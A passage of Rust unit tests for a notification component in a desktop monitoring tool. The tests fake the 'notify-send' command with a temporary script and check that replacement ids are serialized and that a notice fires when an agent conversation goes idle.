            assert!(second.join().unwrap().is_err());
            return;
        }
        let dir = heron_core::test_tmp().join(format!("heron-notify-test-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let stand_in = dir.join("notify-send");
        std::fs::write(&stand_in, "#!/bin/sh\necho 7\nexec sleep 600\n").unwrap();
        std::fs::set_permissions(&stand_in, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        let path = format!("{}:{}", dir.display(), std::env::var("PATH").unwrap_or_default());
        let out = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "notify::tests::a_notification_replaced_leaves_nothing_waiting",
            ])
            .env(ALONE, "1")
            .env("PATH", path)
            .output()
            .unwrap();
        std::fs::remove_dir_all(&dir).unwrap();
        let said = String::from_utf8_lossy(&out.stdout);
        assert!(out.status.success() && said.contains("1 passed"), "{said}");
    }

    #[test]
    fn rapid_same_slot_notices_serialize_and_clear_waiting_before_reap() {
        let slots = Arc::new(Mutex::new(BTreeMap::new()));
        let shown = Arc::new(Mutex::new(BTreeMap::new()));
        let notice = Notice {
            item: "a1".to_owned(),
            slot: "a1".to_owned(),
            title: "Hello".to_owned(),
            body: "World".to_owned(),
        };

        // 1. A notice that exits cleanly on its own clears `waiting` before reaping so a follow-up
        //    replaces its notification id without sending SIGTERM to an already-exited PID.
        let opened = show_in(&slots, &shown, &notice, |_| {
            feed::start("sh", &["-c", "echo 42; echo open"])
        })
        .unwrap();
        assert!(opened);
        let entry = *shown.lock().unwrap().get("a1").unwrap();
        assert_eq!(entry.number, 42);
        assert_eq!(entry.waiting, None);

        // 2. Two rapid concurrent notices for the same slot serialize cleanly: the second waits for
        //    the first to register id 101, sends `--replace-id=101`, and stops the first waiter.
        let (first_started_tx, first_started_rx) = std::sync::mpsc::channel();
        let slots1 = Arc::clone(&slots);
        let shown1 = Arc::clone(&shown);
        let notice1 = notice.clone();
        let t1 = std::thread::spawn(move || {
            show_in(&slots1, &shown1, &notice1, |_| {
                let child = feed::start("sh", &["-c", "sleep 0.05; echo 101; exec sleep 30"]);
                let _ = first_started_tx.send(());
                child
            })
        });
        first_started_rx.recv().unwrap();
        let mut saw_replace_arg = false;
        let t2 = show_in(&slots, &shown, &notice, |args| {
            saw_replace_arg = args.contains(&"--replace-id=101");
            feed::start("sh", &["-c", "echo 102; echo open"])
        });
        assert!(saw_replace_arg, "second call should wait for first and replace id 101");
        assert!(t2.unwrap());
        assert!(!t1.join().unwrap().unwrap());
        assert_eq!(shown.lock().unwrap().get("a1").unwrap().number, 102);
    }

    #[test]
    fn antigravity_desktop_conversation_notifies_when_turn_finishes() {
        let mut watch = Watch::default();
        let make = |active: bool| Item {
            id: "antigravity:conv-1".to_owned(),
            source: crate::model::Source::Process,
            kind: crate::model::Kind::Agent,
            isolation: crate::model::Isolation::Process,
            name: "Adding Antigrav Support".to_owned(),
            running: true,
            started_by: "Antigravity".to_owned(),
            owner: None,
            uses: crate::model::Uses::default(),
            now: if active { "working" } else { "waiting for you" }.to_owned(),
            active,
            since: Some(100),
            detail: Detail::Agent {
                state_file: None,
                harness: "antigravity".to_owned(),
                pid: 0,
                folder: Some("/home/u/heron".to_owned()),
                pane: None,
                session_file: None,
                last_deed: None,
                helpers: Vec::new(),
                asks: Vec::new(),
                worker: None,
            },
            ending: None,
        };
        let accepted = Accepted::default();
        assert!(watch.news(&[make(true)], &[], &[], &accepted, 100, headline).is_empty());
        let notices = watch.news(&[make(false)], &[], &[], &accepted, 120, headline);
        assert_eq!(notices.len(), 1);
        assert_eq!(notices[0].title, "Adding Antigrav Support waits for you");
    }
}
